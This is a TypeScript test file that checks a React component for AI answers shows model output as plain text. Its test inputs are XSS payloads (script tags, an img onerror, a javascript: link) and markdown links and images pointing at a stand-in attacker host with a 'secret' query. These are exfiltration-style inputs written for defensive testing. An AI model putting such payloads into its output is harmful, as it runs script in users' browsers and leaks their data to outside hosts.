import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { Answer } from "./Answer";

function html(text: string): string {
  return renderToStaticMarkup(<Answer text={text} sources={[]} onOpenSource={() => undefined} />);
}

describe("answers are text, never live markup (section 13)", () => {
  it("drops raw HTML written by the model", () => {
    const out = html('Hello <script>alert(1)</script><img src="x" onerror="alert(2)"><iframe src="/"></iframe> there');
    expect(out).not.toMatch(/<script|<iframe|onerror|<img/i);
    expect(out).toContain("Hello");
  });

  it("shows a link's target as text instead of a link", () => {
    const out = html("See [the notes](http://attacker.test/?q=secret) and <http://plain.test>.");
    expect(out).not.toContain("<a");
    expect(out).toContain("the notes");
    expect(out).toContain("(http://attacker.test/?q=secret)");
    expect(out).toContain("http://plain.test");
  });

  it("shows an image as text, so nothing is fetched", () => {
    const out = html("![chart](http://attacker.test/pixel.png?q=secret)");
    expect(out).not.toContain("<img");
    expect(out).toContain("[image: chart (http://attacker.test/pixel.png?q=secret)]");
  });

  it("keeps a javascript: link from becoming anything clickable", () => {
    const out = html("[click](javascript:alert(1))");
    expect(out).not.toContain("<a");
    expect(out).not.toContain("href");
  });
});
